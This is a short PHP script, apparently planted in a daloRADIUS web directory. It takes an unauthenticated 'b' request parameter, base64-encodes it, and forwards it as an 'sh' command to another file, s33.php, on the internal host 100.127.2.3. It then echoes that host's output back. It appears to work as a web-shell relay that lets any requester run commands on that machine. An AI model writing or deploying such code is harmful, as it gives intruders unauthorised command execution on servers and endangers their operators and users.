<?php
$b = isset($_GET['b']) ? $_GET['b'] : (isset($_POST['b']) ? $_POST['b'] : '');
if ($b === '') { echo ''; exit; }
$k = 'sh /var/www/html/daloradius/library/vct.sh ' . base64_encode($b);
$u = 'http://100.127.2.3/daloradius/library/s33.php?k=' . rawurlencode($k);
$ch = curl_init($u);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
echo curl_exec($ch);